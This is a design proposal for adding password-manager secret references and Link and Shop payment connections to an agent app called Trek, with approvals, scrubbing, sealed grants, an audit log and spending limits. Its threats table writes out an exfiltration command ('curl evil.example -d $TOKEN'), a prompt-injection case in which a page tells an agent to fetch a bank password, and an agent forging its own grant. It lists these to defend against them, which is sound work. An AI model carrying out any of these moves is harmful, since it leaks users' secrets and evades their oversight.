# Connections for secrets and payments (design, 2026-12-09)

**Status: proposal. Nothing here is built.** This page is for the owner to approve, change or turn
down before any code is written. "Decisions for the owner" at the end lists what needs an answer.

The ask: more connections in Settings › Connections, above all password managers, so an agent can
name a secret (`op://Dev/Stripe/test-key`) and Trek fetches it when it's used. Also Link (Stripe)
and Shop (Shop Pay) as payment connections. The rules asked for:

- A secret's value never goes into a transcript, a log, telemetry or the model's context, where
  that can be avoided. Output is redacted.
- Every use is approved, with a card on the phone too. Access is scoped per project, and every
  use is written to an audit log.
- Each purchase needs the user's explicit approval of its amount and merchant. Spending limits
  apply, and Trek never stores card data.

## Recommendation

**Build secret references first, with two providers: Trek's own Keychain store and 1Password.**
Then Link, then Shop. Bitwarden, Doppler and Infisical come after that, on the same reference layer.

Why secrets first, and why these two:

1. **Most of it exists already.** `request_secret` has a private card, a 0600 file handoff, value
   scrubbing in transcripts, logs, crash reports and phone frames, and a phone answer
   (`secret_answer`). A reference is the same handoff with a provider supplying the value instead
   of the user's typing. The approval card, permission rules, phone approvals and the Keychain
   wrapper are all in place. What's new is the provider layer, the "Trek runs it" mode, the grants
   and the audit log.
2. **1Password's official integration suits this design.** Its reference syntax
   (`op://vault/item/[section/]field`) is a published standard that agents already know. Its
   desktop-app integration prompts the user with Touch ID itself. So Trek never holds a master
   password or a long-lived token.
3. **The Keychain store needs no other app.** It works on all three platforms through
   `trek_core::keychain` (Credential Manager on Windows, the Secret Service on Linux). It's also how
   a user without a password manager gets references.
4. **Payments carry more risk, and partner programs gate parts of them.** They need the approval
   card, audit log and limits built for secrets anyway, so they come second. Link is the first
   payment connection because any local client can use it today through `link-cli` (US and
   Canadian customers). Shop's in-agent checkout completion is for clients Shopify has approved,
   which Trek isn't yet.

Apple's Passwords app is not a candidate: Apple gives other apps no way to read it (see below).

## What Trek has today

All of this was read from the tree at `83f7f593`.

- **Settings › Connections** (`crates/trek-app/src/settings_view/connections.rs`). Each row has
  the same shape: a mark, a name, what agents do with it, one status line (Connected, Off, Not
  open, Not installed, Checking…) and the next step. Sections: Apps (Paper, Figma), MCP servers
  (the user's own), and In your agents (read-only). New connections slot in as two more sections.
- **`request_secret`** (`trek_ipc::SECRET_TOOL`; `crates/trek-app/src/workspace/permission_requests.rs`;
  `crates/trek-core/src/session_secrets.rs`):
  - The agent names a secret and says why. A card asks the user, and the value goes into a 0600
    file under `<data>/session-secrets/<thread>/`. The agent gets only the path.
  - `session_secrets::remember` registers the value so that `scrub` takes it out of transcripts,
    log lines (`trek-logging`), crash reports and anything a paired device is sent.
  - A paired device may answer the card (`secret_answer`, docs/MOBILE.md). The iPhone app doesn't
    offer that card yet.
  - Values shorter than 4 bytes aren't scrubbed (`MIN_SCRUBBED`).
- **The Keychain wrapper** (`crates/trek-core/src/keychain.rs`). Reads are quiet: an item saved by
  another build comes back `Locked` instead of prompting. MCP servers' env and header values are
  already kept there (`settings.rs`, `stash_secrets`).
- **Scrubbing by shape** (`crates/trek-core/src/scrub.rs`, `trek_core::scrub::redact_secrets`):
  key-shaped strings, `Bearer …`, `password: …` and PEM blocks, for logs and shared transcripts.
- **Approvals.**
  - The thread's hand-holding level: Supervised, Auto-accept edits, Auto or Full access.
  - Permission rules (allow, ask or deny) in Settings › Permissions. A deny holds at every level.
  - Approval cards show text through `approval_text::shown`, so hidden characters and padding
    can't disguise a command.
  - Phone approvals ask for Face ID before "Allow for session" or adding a rule. Push goes through
    Web Push (encrypted) or ntfy (the server can read it).
- **The Browser.** Trek's script runs in an isolated world the page can't reach and recognises
  password fields. Typing into one asks unless the thread has Full access. Passkeys are signed by
  the Secure Enclave with the user's presence each time (`crates/trek-passkeys`). The same
  isolated-world path can fill a field without the agent ever holding the value.
- **Sealed grants** (`crates/trek-core/src/plugins/grant.rs`). Plugin permissions only count with
  an HMAC whose key lives in the Keychain. An agent that edits Trek's settings files can't grant
  itself anything. Per-project secret grants can use the same seal.
- **Not there:** an audit log of any kind, a per-project secrets scope (`ProjectPrefs` has
  none), and spending limits.

**What Trek can't do today:** scrubbing happens on Trek's copy. When Claude Code or Codex runs a
command that prints a value, the model provider has it before Trek sees the output. Trek can
take it out of its transcript, its logs and the phone, but it can't recall what the provider
received. This design therefore prefers ways of using a secret in which the value never reaches
the agent's tool output at all. Trek's own harness (`trek-agents`' `direct.rs`) owns its loop, so
there Trek could also scrub tool results before they go to the model. Today it scrubs only the
overflow file it saves (`direct.rs`, the `trek-output` file).

## What each provider offers (as of 2026-12-09)

Read from each provider's own documentation, linked. Things that change fast are dated.

### Secrets

| Provider | Official ways in | Reference syntax | How it authenticates | Fit for Trek |
|---|---|---|---|---|
| **1Password** | `op` CLI (`op read`, `op run`, `op inject`); SDKs for Go, JS and Python; Environments MCP server; Connect server; Credential Broker (preview) | `op://vault/item/[section/]field`, case-insensitive, `?attribute=otp` for a one-time code ([syntax](https://developer.1password.com/docs/cli/secret-reference-syntax/)) | Desktop app: Touch ID or Windows Hello, then 10 minutes of inactivity, 12 hours at most. Service account token: vaults it's scoped to; can't reach Personal or Private | **Best.** A real reference standard, a human-in-the-loop prompt from 1Password itself, nothing long-lived in Trek |
| **Bitwarden Password Manager** | `bw` CLI (`bw get password <item>`, `bw serve` REST on localhost); `@bitwarden/mcp-server` | None. Items by name or id, fields by command | `bw unlock` with the master password (prompt, `--passwordenv`, `--passwordfile`) gives a `BW_SESSION` key | **Weak.** Trek would have to hold a session key that unlocks the whole vault. Its MCP server hands vault items to the model (its own README warns of this) |
| **Bitwarden Secrets Manager** | `bws` CLI (`bws secret get <uuid>`, `bws run`); SDKs, including Rust | None. Secrets by UUID | Machine-account access token (`BWS_ACCESS_TOKEN`), scoped to projects | **Good** for project secrets: token in the Keychain, scoped by Bitwarden |
| **macOS Keychain** | Security framework (`SecItemCopyMatching`), `security find-generic-password -w` | None of its own | Items Trek saves are Trek's to read quietly. Other apps' items show macOS's "Trek wants to use…" prompt | **Good** as Trek's own store, and already used. Reading other apps' items is not proposed |
| **Apple Passwords** | None for reading. AutoFill in fields the user picks; Credential Exchange (`ASCredentialExportManager`/`ImportManager`, macOS 26+) moves credentials between password managers, started by the user in a system sheet | n/a | n/a | **Not a connection.** Credential Exchange is for apps that are credential managers, which Trek shouldn't become. Web-browser credential APIs need Apple's managed browser entitlement, which Trek's own signature can't carry (see `crates/trek-passkeys/src/lib.rs`) |
| **Doppler** | `doppler` CLI (`doppler secrets get NAME --plain`, `doppler run --`); MCP server (manages Doppler through its API) | None. Project, config and name | Personal token via `doppler login`, or a service token scoped to one config | **Fine, later.** A CLI provider with a Trek-defined reference |
| **Infisical** | `infisical` CLI (`infisical run`, `infisical secrets get`); SDKs (Rust among them); **Agent Vault**, a proxy that attaches credentials to an agent's outbound requests so the agent never holds them | None for agents. Within Infisical, `${env.KEY}` references between secrets | Machine identities (universal auth and others) | **Fine, later.** Agent Vault is the same idea as "Trek runs it" at the network layer, worth reading before building that mode |

Also relevant from 1Password:

- [**1Password for Agents**](https://support.1password.com/1password-for-agents/) (published
  December 1, 2026) fills logins into an agent's browser after the user approves in 1Password. The
  agent never sees the credentials, and an approval lasts up to 30 days for that site.
  - It's for partner apps only (ChatGPT Work, Dots, Grok Bot, Instinct, Muse, Town today), which
    have signed an agreement and passed a security review. Trek isn't one; there is a waitlist.
  - It needs individual or family accounts and the Personal or Private vault.
- **`op run` masks secrets in stdout and stderr by default**
  ([reference](https://www.1password.dev/cli/reference/commands/run.md)). That is the behaviour the
  "Trek runs it" mode below copies.
- **SDK desktop authorization is per process** and names the process in its prompt
  ([security model](https://www.1password.dev/sdks/desktop-app-integrations.md)).
- **The CLI's desktop authorization is per terminal session.** On a Mac it's keyed on the `tty`
  and its start time ([CLI integration security](https://www.1password.dev/cli/app-integration-security.md)).
  How a Trek process with no `tty` is authorized needs a spike (see Phase 1).
- **The Environments MCP server never returns values to the agent**
  ([docs](https://www.1password.dev/environments/mcp-server.md)). It mounts `.env` files that the
  agent can still read.
- **1Password's own tutorial warns** that handing raw credentials to a model "is not our
  recommended integration approach" ([tutorial](https://www.1password.dev/sdks/ai-agent.md)).
- **Service-account rate limits:** 1,000 reads an hour per token on individual, Families and Teams
  accounts; 10,000 on Business ([limits](https://www.1password.dev/service-accounts/rate-limits.md)).

### Payments

**Link Agent Wallet** (Stripe;
[overview](https://docs.stripe.com/agentic-commerce/agents/link-agent-wallet.md),
[spending](https://docs.stripe.com/agentic-commerce/agents/link-agent-wallet/use-link-wallet-pay-online.md),
[link-cli](https://github.com/stripe/link-cli)):

- **Spend requests.** The agent creates a spend request with an amount (minor units), a merchant
  name and URL, line items, totals, and a context of at least 100 characters. The user approves it
  in the Link app or on link.com, through a push from Link. Approval has 30 minutes.
- **Three kinds of credential:**
  - a one-time virtual card (the default; an agentic network token or a single-use card number);
  - a Link Pay Token, for Stripe checkouts that expose `.AiAgentPaymentSteering`;
  - a Shared Payment Token, for sellers' APIs and the Machine Payments Protocol (MPP).
- **Card details stay out of stdout.** `link-cli` returns them only on request (`--include card`).
  `--output-file` writes them to a 0600 file and leaves only the brand, last four digits and
  expiry on stdout. Stripe recommends this for agents, to keep card numbers out of transcripts.
- **Amount changes.** Raising the amount needs a new approval. A charge above the approved amount
  comes back as `re_authorize`.
- **Account limits.** `user-info retrieve` reports Link's limits: per transaction, daily and
  30-day.
- **Auto-approval.** "Link balance" with an approval policy lets purchases under a threshold go
  through without asking. **Trek won't use it** (see "Payments").
- **Sign-in.** `link-cli auth login` uses a device flow: a URL and a phrase. Its credential file
  can be put anywhere with `--auth` or `LINK_AUTH_FILE`; `LINK_ACCESS_TOKEN` bypasses it.
- **Other routes.**
  - The OAuth authorization-code flow for hosted agents is in private preview, with a registered
    client.
  - `link-cli --mcp` runs it as an MCP server. That would put spending in the agent's hands
    directly, so Trek won't hand it to agents.
- **Availability.** Agent payments are for US and Canadian customers; the sellers can be anywhere.
  Some categories are restricted (MCC 5967, 7273, 7995, 5993 among them).

**Shop MCP** (Shopify; [agents overview](https://shopify.dev/docs/agents.md),
[Shop MCP](https://shopify.dev/docs/agents/shop-mcp.md), [tools](https://shop.dev/docs/tools.md),
[checkout](https://shop.dev/docs/checkout.md), [spend requests](https://shop.dev/docs/spend-requests.md),
[authentication](https://shop.dev/docs/authentication.md)):

- **The server.** A hosted MCP server at `https://mcp.shop.com/` (MCP spec `2026-07-28`). There's
  also a `shop` CLI. Search, carts and checkouts work without sign-in or an API key.
- **Sign-in.** Shop's OAuth device flow (`accounts.shop.app`, scope `personal_agent`). An app that
  others install should register its own client, so shoppers see its name.
- **Without approved-client status:** the agent builds the cart and checkout, and the shopper pays
  on the merchant's page (`continue_url`, where Shop Pay is offered). The checkout's id and
  `continue_url` carry a key, and must be kept out of logs.
- **`complete_checkout`** (paying with Shop Pay inside the agent) is for **approved clients**, or
  for paying under a spend permission. Shop's own rule: show the merchant, the summary unchanged and
  the offered payment methods, have the shopper choose one, and never pick a default.
- **Spend requests** (`create_spend_request`) give a single-purchase card for a store not on
  Shopify, approved by the shopper in Shop. `shop spend-request get --include card --output-file`
  writes it to a 0600 file.
- **Spend permissions** pre-approve a budget so the agent pays without asking each time. They're
  for approved clients only, and **Trek won't use them**.
- **The protocol.** Both Shop and Stripe build on the **Universal Commerce Protocol** (UCP,
  [ucp.dev](https://ucp.dev)). Stripe's agentic-commerce protocol page now describes UCP.

## Design

### Connections in Settings

Two new sections in Settings › Connections, with rows of the existing shape:

- **Secrets.**
  - **Trek** (Keychain): "N secrets" · Add.
  - **1Password**: Not installed · CLI integration off · Locked · Connected · account name. The
    step is "Turn on CLI integration" or "Sign in with a service account".
  - **Bitwarden Secrets Manager**: Add access token. Later: Doppler and Infisical.
- **Payments.**
  - **Link**: Not signed in · Connected · email · Link's limits · Trek's limits. Sign-in is a
    sheet showing link-cli's device phrase.
  - **Shop**: Not signed in · Connected · email.
  - Each row has its own spending limits and an Activity button.

"In your agents" gains a warning line when an agent loads a server that hands secrets or spending
to the model directly. Examples: `@bitwarden/mcp-server` or `link-cli --mcp` in the user's
`.mcp.json`. The line says what it does and suggests the Trek connection instead. Trek never edits
the agent's own configuration.

### Secret references

A reference names where a secret lives. It is never the secret itself. Agents write references;
Trek resolves them.

| Scheme | Provider | Shape | Whose syntax |
|---|---|---|---|
| `op://` | 1Password | `op://vault/item/[section/]field`, with `?attribute=otp` | 1Password's, passed through verbatim |
| `keychain://` | Trek's own Keychain items | `keychain://NAME` | Trek's |
| `bws://` | Bitwarden Secrets Manager | `bws://<secret uuid>` | Trek's |
| `bw://` | Bitwarden Password Manager (later) | `bw://<item id or name>/<password\|username\|totp\|notes\|field name>` | Trek's |
| `doppler://` | Doppler (later) | `doppler://<project>/<config>/<NAME>` | Trek's |
| `infisical://` | Infisical (later) | `infisical://<project id>/<env>/<path…>/<NAME>` | Trek's |

- **Where the values live.** Trek's own items go in the Keychain under the existing service
  (`dev.trek.Trek`), with account names prefixed `ref:`. The user adds them in Settings (a masked
  field), or saves a `request_secret` answer as one ("Keep as `keychain://GITHUB_TOKEN`").
- **References are kept, but treated with some care.** A reference is not a secret, but its vault
  and item names can say something ("op://Personal/Chase Bank/password"). So references appear in
  the transcript (that's their point) and in the audit log. They never go to telemetry, which
  counts only the scheme (see "Telemetry and privacy").
- **Finding references.** A new tool, `list_secrets`, returns the references this project may use,
  with a label for each and never a value. An agent may also name one that isn't listed; then the
  card says it's new for this project.

### Using a secret: three modes

All of them are tools on `trek-orchestrate` (Trek's IPC server, beside `request_secret`). In each,
Trek resolves the value itself, by running `op read`, `bws secret get` or a Keychain read, and
only after the approval below. The value lives in Trek's memory for the call and is zeroized
afterwards.

1. **Trek runs it** (`run_with_secrets`), the default the tool instructions steer to.
   - **Input:** `{command, env: {NAME: reference}, why, cwd?}`.
   - **What Trek does:** runs the command itself in the thread's folder and shell, with those
     variables set for that process only.
   - **What comes back:** stdout and stderr, scrubbed of each value before they return, and the
     exit code.
   - **Why it's the default:** the value never passes through the agent's process or its tool
     output, so it can't reach the model even when the command prints it. It works as `op run`'s
     masking does.
   - **Permission rules still apply:** a deny rule for the command holds. A process the command
     starts in the background is ended with the call; anything else would outlive the approval.
2. **Fill in the Browser** (`browser_fill_secret`).
   - **Input:** `{reference, element ref}`.
   - **What Trek does:** fills a field in Trek's Browser from its isolated world. The value goes
     from Trek into the page and nowhere else.
   - **Where it may fill:** only on the origins the grant names, and only into a password,
     username or one-time-code field. Any other field asks explicitly ("Fill into a visible text
     field?"), since a screenshot would show it.
   - **What the agent reads back:** `browser_snapshot` shows the field as
     `[filled from op://…]`, never its value.
   - **How it compares:** this is 1Password for Agents' model, with Trek as the browser.
3. **A file** (`use_secret`, `as: "file"`), when neither of the above fits: a tool that reads a
   file, or a long-running process the agent starts itself.
   - **What Trek does:** the existing `session_secrets` handoff, and the agent gets a path.
   - **Lifetime:** the file is deleted when the turn ends, not when Trek quits (shorter than
     `request_secret`'s files today).
   - **The risk, stated plainly:** the agent's own command can print the value, and then the model
     provider has it. The card for this mode says so.

Not offered: a tool that returns the value to the agent. If a user really needs that, they can
paste the value in chat themselves.

### Keeping values out of everything

The strongest protection is by construction: no tool result ever holds a value. Behind that,
redaction catches what leaks through:

- **Every resolved value is registered** with `session_secrets::remember`, with its common
  encodings: base64 (standard and URL-safe), percent-encoding, and JSON- and shell-escaped forms.
  Existing `scrub` call sites then take it out of transcripts, log lines, crash reports, phone and
  machine frames, shared transcripts, queued messages and the Direct harness's saved output.
- **`run_with_secrets` scrubs its output before the agent sees it.** This is the one place where
  Trek stands between the value and the model.
- **The Direct harness** (Trek's own loop) should scrub every tool result before it goes to the
  model, not only its saved overflow file. That is a small change in `direct.rs`, and it makes
  Trek's own agent leak-proof for every mode.
- **Short values.** A value under 4 bytes can't be scrubbed by value (`MIN_SCRUBBED`). The card
  says so when it resolves one. Such values are rare: PINs, mostly.
- **What's out of reach:** an agent CLI's own history files (`~/.claude`, `~/.codex`) and the model
  provider's copy. The design keeps values out of them with the "Trek runs it" and Browser modes.
  It does not pretend to clean them afterwards.

### Approval for each use

A secret's card (in the thread, over the composer, like every approval card) shows:

- the reference, verbatim, and its provider's mark;
- the mode: the command for "Trek runs it" (through `approval_text::shown`), the site and field for
  a fill, or the risk line for a file;
- the agent's reason;
- "New for this project" when no grant covers it.

Buttons: **Deny** · **Allow once** · **Allow in this project…**. The last is a menu: for an hour,
until Trek quits, or always for this reference. It writes a sealed grant (next section).

- **Holds at every access level, Full access included.** The ask is about where a secret goes, not
  about how the agent works. A standing grant the user gave is the only thing that skips it.
- **The provider may ask too.** 1Password's own Touch ID prompt is its gate, not Trek's, and it
  stays.
- **On the phone.** A new `needs.kind`, `secret_use`, carries the same fields:
  - The value is never in it. Nothing is typed on the phone; the value is resolved on the computer
    that runs the thread.
  - Allow once is a tap. Allow in this project asks for the device owner first (Face ID or the
    passcode), as Allow for session does today. The Mac's Settings › Phone can switch phone grants
    off, as it does `session_approvals`.
  - The push note says "A secret needs your OK" and, with names on, the project. It never carries
    the reference, since ntfy can read its notes.
- **Every answer goes to the audit log:** who answered, which device, and when.

### Per-project scope

A **grant** is the user's yes, ahead of time, for one project. Its fields:

- the project's id;
- a reference, exact or ending in `/*` for a whole vault or item;
- the modes allowed;
- for Browser fills, the origins (`https://github.com`);
- an expiry, or none;
- whether uses still ask.

- **Where grants live.** In Trek's settings beside `ProjectPrefs`, each one sealed as plugin
  grants are (an HMAC under a Keychain key, `plugins/grant.rs`). A grant an agent writes into the
  file counts for nothing. Grants never live in the repository: a file in the project is the
  agent's to write.
- **The default.** A project starts with no grants. Uses ask, and "Allow in this project" makes
  one.
- **Which threads a grant covers.** A grant covers threads in that project and its worktrees.
  Sub-agents and threads started with `delegate_task` or `start_thread` use the project they run
  in. A bot or routine with no project has no grants, so every use asks.
- **Other computers.** A thread running on another machine resolves on that machine, with that
  machine's providers and grants. Grants don't travel between machines.

### Audit log

`<data>/audit/connections.jsonl` holds one JSON line per event. It is made with `trek_private`
(0600, in a 0700 folder).

- **What's recorded:**
  - which event it was: a request, an approval or denial, the resolution's outcome, a provider's
    refusal, or a purchase step;
  - when, and the thread, project, agent and machine;
  - the reference, the mode, and the command as the card showed it (scrubbed), or the origin;
  - who decided: this Mac, or a named device;
  - for payments: the merchant, its URL, the amount and currency, the provider's request id, and
    the issued card's brand and last four digits. Never the number, the CVC or the expiry.
- **Making changes show.** Each line carries the SHA-256 of the line before it, and the latest hash
  is kept in the Keychain. An edit breaks the chain, and a truncation no longer matches the stored
  hash. Neither can stop a program running as the user from deleting the file, but Trek then says
  the log was tampered with instead of showing a clean slate.
- **Where it shows:** Settings › Connections › Activity, which can filter by project, connection
  and thread, and export to CSV. The thread itself has a quiet line for each use: "Used
  op://Dev/Stripe/test-key · allowed once".
- **Retention:** 12 months by default, adjustable. Delete all Trek data removes it (`wipe.rs`,
  docs/PRIVACY.md). It is never sent anywhere.

### Payments

The rules, enforced in Trek and not left to the agent's instructions:

1. **Each purchase needs its own explicit approval in Trek of the merchant, the amount and the
   currency.**
   - There are no standing grants and no "allow for session". The access level, Full access
     included, makes no difference.
   - Approval needs the user's presence: Touch ID or the login password on a Mac (`LAContext`, as
     passkeys do), Windows Hello on a PC, and Face ID or the passcode on the phone.
   - The provider's own approval (Link's app, Shop) still follows. That makes two gates, and both
     are the user's.
2. **The card shows the provider's numbers, not the agent's.**
   - Trek reads the amount, merchant and line items back from the provider itself: Link's spend
     request object, or Shop's `get_checkout`. The agent's words are not trusted.
   - The merchant's domain is shown on its own, in punycode when it has non-ASCII letters.
   - If the total changes after approval (shipping or tax found at checkout), the purchase stops
     and asks again, as Link's `re_authorize` does.
3. **No card data is stored in Trek.**
   - Trek fetches a virtual card with `--output-file` into a private file under Trek's data
     folder, reads it into memory, and deletes the file at once.
   - It fills the card into the checkout from the Browser's isolated world, then zeroizes it. The
     agent sees only the brand and last four digits.
   - Link Pay Tokens and Shop Pay don't involve a card number at all, so they're preferred where a
     checkout offers them.
4. **Spending limits are Trek's own and are checked before the provider is asked.**
   - Limits: per purchase, per day and per 30 days, for all purchases and optionally for each
     project.
   - Defaults: none. The user sets limits when connecting, and the first purchase can't be made
     until they have.
   - Link's own limits (`agent_wallet_spend_limits`) show beside Trek's. Shop's spend-request
     limit is the approved amount.
   - A purchase over a limit is refused with the reason. Raising a limit is a Settings change,
     made on the Mac only.
5. **No auto-approval features.** Trek never calls Link's balance approval policies
   (`use_approval_policy`) or Shop's `create_spend_permission`. Each of those lets purchases happen
   without a per-purchase yes.
6. **Agents never get the payment tools themselves.**
   - Trek runs `link-cli` and calls Shop MCP itself, behind its own tools. It never hands
     `link-cli --mcp` or Shop's spend and complete tools to a session.
   - The Link credential file lives in Trek's private data folder (`--auth`), out of the default
     place.
   - When a payment connection is on, Trek adds default **ask** rules to Settings › Permissions
     (visible and removable) for `link-cli spend-request*`, `shop checkout complete*` and
     `shop spend-request*`, so an agent running the CLI on its own still meets a card. Those rules
     only see commands; a user who has signed into `link-cli` themselves outside Trek is outside
     this design.

**Link flow:**

1. The agent calls `purchase_request` with the merchant name and URL, the amount, the currency,
   line items, the credential type it wants and its reason. Trek checks its limits and the
   restricted categories it knows of.
2. Trek runs `link-cli spend-request create --no-request-approval`, using its own request id as the
   idempotency key, and reads the request back. The Trek card shows the merchant, the amount and
   the items. The user approves with Touch ID or Face ID.
3. Trek calls `request-approval`. Link pushes to the Link app, and Trek's card says "Approve it in
   Link too", with the approval URL. Trek polls until the request is approved, denied or expired,
   within Link's 30 minutes.
4. Payment:
   - For a Stripe checkout with a Link Pay Token field, Trek fills the token.
   - Otherwise Trek fetches the virtual card to its private file and the agent calls
     `browser_fill_payment` with the checkout's field refs. The fill is refused on any origin other
     than the merchant URL the user approved.
   - The agent submits the order.
5. The outcome goes into the audit log. Trek reports it to Link (`link-cli report`) only with the
   user's yes to sharing it, since it names the domain.

Shared Payment Tokens and MPP (paying an API rather than a web checkout) are left for later: they
need a seller that accepts them, and the same card covers them unchanged.

**Shop flow, in two steps:**

- **Step 1: no partner approval needed.**
  - Trek proxies Shop MCP's read, cart and checkout tools to the agent under a Trek server name:
    search, `create_cart`, `create_checkout`, `update_checkout` and `get_checkout`.
  - When the shopper is ready, Trek reads the checkout itself and shows a card with the merchant,
    the total and the items. "Open checkout" opens `continue_url` in Trek's Browser (or the user's
    own), where the user pays with Shop Pay.
  - Trek never completes the purchase. The user's own click on the merchant's page is the
    approval.
  - `continue_url` and checkout ids are registered as secrets for scrubbing, since they carry a
    key.
- **Step 2: if Shopify approves Trek as a client.**
  - `complete_checkout` goes behind the purchase card. The card lists the offered payment
    instruments for the user to pick (no default, per Shop's rules), then asks for Touch ID or
    Face ID.
  - `create_spend_request` covers stores not on Shopify, with the same card-fill path as Link.
  - Shop sign-in uses Trek's own registered client, so shoppers see "Trek". Trek never poses as
    another client, as with Figma (`connections.rs`).

### Threats and what answers each

| Threat | Answer |
|---|---|
| A page or file the agent reads tells it to fetch `op://Personal/Bank/password` | The card shows the reference and "New for this project". The user's no ends it. Grants are per project and exact by default |
| The agent sends a secret somewhere: `curl evil.example -d $TOKEN` | The card for "Trek runs it" shows the whole command. Fetch and command deny rules hold. Open question: hosts per grant (below) |
| The agent writes itself a grant | Grants are sealed with a Keychain key. A written one counts for nothing |
| A malicious page in the Browser asks for a fill | Fills only go to the origins in the grant, decided by WebKit's origin rather than the page's word |
| The agent inflates or invents a purchase | The card shows the provider's own numbers. Limits are checked first. Each purchase is approved alone, with presence. Any later change asks again |
| A lost or stolen phone | Device-owner auth for grants and purchases. The Mac decides whether phones may grant. Revoke the device in Settings › Phone |
| Values in logs, crash reports or telemetry | Scrubbed by value and by shape. Telemetry carries no text at all (below) |
| Malware running as the user | Out of scope, as it is for 1Password's own integration ("accepted risks"). It can read the user's files whatever Trek does |

### Telemetry and privacy

- **Usage counts (opted in) carry:** which connection kinds are set up; uses per kind; approvals
  and denials per kind; and payment counts with outcomes.
- **Never sent:** references, vault, item or project names, merchants, amounts or command lines.
- **docs/PRIVACY.md gains:** a row for `audit/`, and a line saying Delete all Trek data removes
  the audit log, the grants and each connection's tokens. The tokens are Keychain items under
  `dev.trek.Trek`, which the wipe already removes.

### Platforms

- **The same on every platform:** `op`, `bws`, `doppler`, `infisical`, `link-cli` and `shop`.
  The last two are npm packages, which Trek can run with its own Node (the parity ledger's
  "Node.js for npm-only agents").
- **The Keychain store** uses `trek_core::keychain` everywhere.
- **Presence checks:** Touch ID or the password on a Mac. On Windows, Windows Hello
  (`UserConsentVerifier`), or a typed confirmation where Hello isn't set up. On Linux, the
  password, through polkit where it exists.
- **Browser fills** follow the Browser's own parity: the isolated world exists on all three.
- **Each phase gets ledger rows** in `docs/parity/ledger.toml`.

## Phases

| Phase | What | Size |
|---|---|---|
| **1** | The reference layer; `keychain://` and `op://` (desktop app and service account); `list_secrets`, `run_with_secrets`, `use_secret`; the card on the Mac and on the phone (`secret_use`, iPhone app included); sealed grants per project; the audit log and its Activity page; scrubbing every tool result in the Direct harness | Large: the base for everything after it |
| **2** | Link: sign-in sheet, limits, `purchase_request`, the purchase card with presence, `browser_fill_payment`, Link Pay Tokens | Medium |
| **3** | Shop step 1 (proxy and handoff); `browser_fill_secret` for logins; `bws://` | Medium |
| **4** | Shop step 2, if approved; `doppler://`, `infisical://`, `bw://` | Small to medium each |

Phase 1 begins with two spikes, each a day or two, before anything else:

- **How `op` authorizes a process with no `tty`.** Trek runs it from the app, not a terminal. The
  question is what the prompt names, and how long the authorization lasts. If it's poor, the
  fallback is a small helper built on 1Password's Go SDK, whose authorization is per process and
  names that helper.
- **Can `run_with_secrets` hold up under real agents?** That means streaming output, long-running
  commands, and Codex's sandbox (does a command Trek runs belong inside it?).

## Not doing

- **Reading Apple Passwords**, or other apps' Keychain items. There is no API for the first, and
  the second means a macOS prompt the user can't tell apart from an attack.
- **Becoming a credential manager.** That means no AutoFill provider extension and no Credential
  Exchange import.
- **Returning a value to an agent as a tool result.**
- **Issuing Shared Payment Tokens as a Stripe business.** That would make Trek hold users' payment
  methods.
- **Storing card data**, even encrypted.
- **Auto-approved purchases** under any threshold.
- **Posing as a partner client** of 1Password, Shopify or Stripe.

## Decisions for the owner

1. **The order:** secrets (Keychain and 1Password) first, then Link, then Shop. Or Link first, if
   payments matter more right now?
2. **Standing grants for secrets.** Should "Allow in this project" exist, and with which longest
   expiry? (Proposed: an hour, until Trek quits, or always. "Always" is per exact reference only.)
3. **Hosts per grant.** Should a grant name the hosts a secret may be sent to? "Trek runs it"
   would then refuse commands that reach elsewhere. This is strong, but reading hosts out of
   arbitrary commands is heuristic (permission rules already parse shell lines).
4. **Default ask rules** for agents calling `op read`, `bw get`, `bws secret get`, `doppler secrets`,
   `infisical secrets`, `link-cli spend-request` and the Shop CLI directly, when that connection is
   on. (Proposed: yes for payments; for secrets, only offer them.)
5. **Partner programs.** Should Trek apply to Shopify for `complete_checkout`, register a Shop
   client and a Link OAuth client, and join 1Password for Agents' waitlist? Each takes the owner's
   business details.
6. **Regions.** Link agent payments are US and Canada only. Show the Link row elsewhere as
   "Not available in your region", or hide it?
